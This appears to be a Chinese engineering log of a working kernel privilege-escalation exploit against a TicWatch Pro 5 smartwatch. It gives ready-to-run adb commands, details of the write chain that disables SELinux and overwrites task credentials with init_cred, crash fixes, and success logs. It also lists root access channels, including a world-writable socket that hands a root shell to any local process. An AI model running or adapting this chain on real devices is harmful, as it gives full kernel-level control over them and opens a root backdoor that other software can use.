# Round 62 — **root shell 达成**（含外部接入通道）

日期：2026-09-30 10:0x · 设备：TicWatch Pro 5 (dace) `C101X36101815`
约束：bootloader 锁定、systemless / partitionless、不持久化（重启即失效）

---

## 一、一条命令拿到 root shell

```bash
# 0) 干净启动（W1 的概率性要求；每次认真尝试前都重启）
adb -s C101X36101815 reboot; adb wait-for-device   # 等 sys.boot_completed=1 后再等 ~15s
adb -s C101X36101815 push tools/ghostlock-app/gl_dace97 /data/local/tmp/gl
adb -s C101X36101815 shell chmod 755 /data/local/tmp/gl

# 1) 注入：W1 关政策（slot 0）→ W2 换 cred（slot 0）+ 补 real_cred（slot 1）
adb -s C101X36101815 shell "cd /data/local/tmp && \
  GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=1 GHOSTLOCK_W2_SECOND=realcred ./gl"

# 2) 之后随时从外部进入 root shell（也可以直接调 /data/local/tmp/su）
adb -s C101X36101815 shell /data/local/tmp/su -c 'id; getenforce'
```

实测输出：

```
uid=0(root) gid=957234584(...) euid=0(root) context=u:r:kernel:s0
Permissive
```

## 二、本轮修的三处（上一轮为什么没成）

| # | 症状 | 根因 | 修法 |
|---|---|---|---|
| 1 | chain 里 W2 的 walk 崩（`fault 0x…0a`） | 我在 W2 前**强制** `select_route_slot(1)`，于是 W2 的第一发占了 slot 1，随后 `W2_SECOND` 又用 slot 1 —— **同一把已被消耗的锁** | 删掉那次强制：W2 的第一发用 slot 0、第二发用 slot 1（`do_one_write` 每阶段都会重新准备页，所以 W2 的页是新的） |
| 2 | 三次 walk 需要三个互不相同的 owner | `rt_mutex_adjust_prio_chain` 会就地改写 **owner 的** PI 树；沿用同一个 task 的 walk 会在 `+0xfa8` 追上上一发的残留链接 | 新增 `set_route_owners(a,b)`（`util.c`）：W1 用 `(leaked current, init_task)`，W2 换成 **`(init_task, child_task)`** —— 这两个都没被 W1 碰过 |
| 3 | payload 一来就 exec → 内核 `commit_creds` BUG | 两个指针**必须同时**指向同一份 cred：`commit_creds()` 有 `BUG_ON(task->cred != old)`（`cred.c:459`）。子进程在**第一发**落地时就 uid 0，而第二发还没打上去 | payload 开头按 `GHOSTLOCK_PAYLOAD_DELAY`（默认 6s）等待配对完成；同时第二发改打 **`real_cred`**（第一发实测命中的是 `cred`） |

另外两处小修：`su` shim 现在用 `/proc/self/exe` 写自身真实路径（不再写死 `/data/local/tmp/gl`）；**hook 脚本从"只记录"改成真的以 root 执行**（上一版漏了执行，是靠预置 hook 测试抓出来的）。

## 三、完整链条（现在每一步都有实测）

```
W1  (页 A, slot 0)          →  写 selinux_state.enforcing := 0        →  enforce=0  [必需且要重试]
W2a (页 B, slot 0)          →  child->cred      := init_cred          →  getuid()==0
W2b (页 B, slot 1)          →  child->real_cred := init_cred          →  两个指针一致，内核不再 BUG
子进程 payload（延迟 6s 后）→  setenforce / 落盘 / 起 socket / 执行 hook / exec shell
```

日志证据（`REP2.log`）：

```
[*] mcast route won seq=1
[+] SELinux permissive
[*] [T+11017ms] Write 1 complete                     ← W1 落地
[*] route owners slot0=ffffff8002bc26c0 slot1=ffffff80390e3600
[*] === W2: cred === target=0xffffff80390e3d98 mode=2
[*] mcast route won seq=1
[-] second write target=0xffffff80390e3d90 mode=2 (same page, no respray)   ← real_cred
[*] mcast route won seq=1
[-] second write routed=1
[GLROOT] payload: doors open
[GLROOT] shell up
```

复现：**W1 落地时 3/3 成功**（`FULL2` / `REP` / `REP2`）；W1 偶发不落地时整链要重来（重启）。

## 四、外部接入通道（本轮实测全部可用）

| 通道 | 实测 |
|---|---|
| `/data/local/tmp/glroot.sock` | `srw-rw-rw- root root`（uid 0 进程创建），每次连接 fork 一个 root `sh -i` |
| `gl --connect [-c CMD]` | `./gl --connect -c 'id; getenforce'` → `uid=0(root) … Permissive` |
| `/data/local/tmp/su` | `su -c 'id'` → `uid=0(root) euid=0(root)`；脚本内容是 `exec <自身路径> --connect "$@"` |
| **`/data/local/tmp/glroot.hook.sh`** | 预置 `echo "hook uid=$(id -u) …" > hook_ran` → 注入后 `hook uid=0 euid=0 enforce=Permissive` —— **接管点确实以 root 执行** |
| `/data/adb/glroot.hook.sh` | 同一机制的第二位置（Magisk 的地盘），留给 root 管理器 |
| `/data/local/tmp/glroot.info` | pid/uid/euid/gid 清点 |
| `GHOSTLOCK_ADB_ROOT=1`（可选） | `setprop service.adb.root 1` + `ctl.restart adbd`，把 `adb shell` 变 root（延迟后台执行） |
| 常驻 `gl` 进程 | `ps` 里 `UID=0`（root shell server） |

root 能力实测：读 `/data/system/users/0/settings_secure.xml`（600 system:system）成功；`ls -la /data/adb`（`drwx------ root root`）成功；`getenforce` → `Permissive`。

**"交给 Magisk" 的用法**：把模块/脚本放到 `/data/local/tmp/glroot.hook.sh`（或 `/data/adb/glroot.hook.sh`），
它在注入瞬间以 uid 0、permissive 的环境执行 —— 想接管 `su` 控制就把 `/data/local/tmp/su` 指向它自己的实现、
或直接起它自己的守护进程。我们只保证"域已放开 + uid 0"这两个前提。

## 五、遗留（不影响使用，但要知道）

1. **`id` 里的 gid（以及 `/proc/self/status` 的 Uid 首字段）是垃圾值**
   （`gid 957234584`、`uid 4294967168`），而 `getuid()/geteuid()` 都是 0。
   原因：`cred`/`real_cred` 直接指向内核 .data 里的**真 `init_cred`**，两发 walk 的 relink 落点把它
   （至少 uid/gid 区）部分写花了。功能无碍（euid 0 + 全 caps + permissive）。
   **干净修法**：改成指向**页内 cred 副本**（mode 1 + `GHOSTLOCK_INIT_CRED_COPY=1`，副本的
   `security` 指向页内合成 `task_security_struct`），这样既不碰 init_cred，也能顺带把域从
   `u:r:kernel:s0` 换成可用域 ⇒ 连 W1 都不需要（一步到位）。**这是下一个最有价值的实验。**
2. **W1 仍是概率性的**（冷启动常常一次就成，失败即重启重试）。
3. 一切都在内存 / `/data/local/tmp`，**重启即失效**（符合 systemless、不持久化的约束）。

## 六、产物

- 二进制：`gl_dace94`（W2 slot 布局 + owner 对）、`gl_dace95`（payload 延迟）、
  `gl_dace96`（shim 用 `/proc/self/exe`）、**`gl_dace97`（hook 真执行 —— 当前推荐版本）**
- 日志：`FULL2.log`（首次成功）、`REP.log`、`REP2.log`（含 hook 验证）、`FULL.log`（上一轮反例）
- 转储：`pstore/dmesg-latest.txt`（`cred.c:459` BUG_ON）、`pstore/dmesg-chain-w2.txt`
- 记录：`.workbuddy/memory/2026-09-30.md`（Round 61/62）
